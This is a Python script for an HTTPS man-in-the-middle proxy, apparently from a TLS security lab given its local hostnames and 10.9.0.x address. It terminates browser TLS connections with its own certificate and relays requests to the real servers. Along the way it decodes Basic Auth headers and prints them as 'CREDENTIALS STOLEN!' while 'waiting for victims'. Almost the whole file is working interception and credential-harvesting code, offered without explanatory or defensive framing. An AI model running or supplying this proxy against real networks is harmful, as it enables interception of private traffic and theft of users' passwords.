#!/usr/bin/env python3

import socket
import ssl
import threading
import re
from base64 import b64decode

# Configuration
PROXY_PORT = 443
BUFFER_SIZE = 4096
CERT_DIR = './server-certs'

DEFAULT_CERT = f'{CERT_DIR}/myserver.crt'
DEFAULT_KEY = f'{CERT_DIR}/myserver.key'

# Port mapping for different servers
PORT_MAPPING = {
    'www.sajayara.com': 4433,
    'httpbin.org': 443
}

def extract_credentials(request_str):
    """Extract passwords and credentials"""
    credentials = []
    
    auth_match = re.search(r'Authorization: Basic ([^\r\n]+)', request_str)
    if auth_match:
        try:
            encoded = auth_match.group(1)
            decoded = b64decode(encoded).decode('utf-8')
            credentials.append(f"Basic Auth: {decoded}")
        except:
            pass
    
    return credentials

def process_request(ssock_for_browser, client_addr):
    """Handle MITM attack"""
    
    ssock_for_server = None
    
    try:
        request = ssock_for_browser.recv(BUFFER_SIZE)
        
        if not request:
            ssock_for_browser.close()
            return
        
        request_str = request.decode('utf-8', errors='ignore')
        
        # Extract hostname
        hostname = 'httpbin.org'
        for line in request_str.split('\r\n'):
            if line.lower().startswith('host:'):
                hostname = line.split(':', 1)[1].strip().split(':')[0].lower()
                break
        
        # Parse request
        first_line = request_str.split('\r\n')[0]
        method = first_line.split()[0] if first_line else "UNKNOWN"
        path = first_line.split()[1] if len(first_line.split()) > 1 else "/"
        
        print(f"\n{'='*70}")
        print(f"MITM ATTACK IN PROGRESS")
        print(f"{'='*70}")
        print(f"Victim:   {client_addr[0]}:{client_addr[1]}")
        print(f"Target:   {hostname}")
        print(f"Request:  {method} {path}")
        
        # Check credentials
        creds = extract_credentials(request_str)
        if creds:
            print(f"\n{'!'*70}")
            print(f"CREDENTIALS STOLEN!")
            print(f"{'!'*70}")
            for cred in creds:
                print(f"   {cred}")
            print(f"{'!'*70}")
        
        # Connect to real server
        target_port = PORT_MAPPING.get(hostname, 443)
        print(f"\n🔗 Connecting to {hostname}:{target_port}...")
        
        if hostname == 'www.sajayara.com':
            # Your local server
            context_client = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            context_client.check_hostname = False
            context_client.verify_mode = ssl.CERT_NONE
            
            sock_for_server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock_for_server.connect(('10.9.0.43', target_port))
            
            ssock_for_server = context_client.wrap_socket(sock_for_server, server_hostname=hostname)
        else:
            # External server
            context_client = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            context_client.load_verify_locations(capath='/etc/ssl/certs')
            context_client.check_hostname = True
            context_client.verify_mode = ssl.CERT_REQUIRED
            
            sock_for_server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock_for_server.connect((hostname, target_port))
            
            ssock_for_server = context_client.wrap_socket(sock_for_server, server_hostname=hostname)
        
        print(f"Connected")
        
        # Forward request
        ssock_for_server.sendall(request)
        
        # Forward response
        total_bytes = 0
        response = ssock_for_server.recv(BUFFER_SIZE)
        
        while response:
            ssock_for_browser.sendall(response)
            total_bytes += len(response)
            
            ssock_for_server.settimeout(1.0)
            try:
                response = ssock_for_server.recv(BUFFER_SIZE)
            except socket.timeout:
                break
        
        print(f"Forwarded {total_bytes} bytes")
        print(f"{'='*70}\n")
        
        ssock_for_server.close()
        ssock_for_browser.close()
        
    except Exception as e:
        print(f"ERROR: {e}")
        if ssock_for_server:
            try:
                ssock_for_server.close()
            except:
                pass
        try:
            ssock_for_browser.close()
        except:
            pass

def start_proxy():
    """Start MITM proxy"""
    
    # Single SSL context with default cert
    context_srv = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context_srv.load_cert_chain(DEFAULT_CERT, DEFAULT_KEY)
    
    sock_listen = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock_listen.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock_listen.bind(('0.0.0.0', PROXY_PORT))
    sock_listen.listen(10)
    
    print("\n" + "="*70)
    print("MITM HTTPS PROXY")
    print("="*70)
    print(f"Listening:  0.0.0.0:{PROXY_PORT}")
    print(f"Using cert: {DEFAULT_CERT}")
    print("="*70)
    print("\nWaiting for victims...\n")
    
    try:
        while True:
            sock_for_browser, client_addr = sock_listen.accept()
            print(f"Connection from {client_addr[0]}:{client_addr[1]}")
            
            try:
                ssock_for_browser = context_srv.wrap_socket(sock_for_browser, server_side=True)
                print(f"TLS handshake complete")
                
                thread = threading.Thread(target=process_request, args=(ssock_for_browser, client_addr))
                thread.daemon = True
                thread.start()
                
            except Exception as e:
                print(f"Handshake failed: {e}")
                try:
                    sock_for_browser.close()
                except:
                    pass
            
    except KeyboardInterrupt:
        print("\n\nShutting down...\n")
    finally:
        sock_listen.close()

if __name__ == '__main__':
    start_proxy()
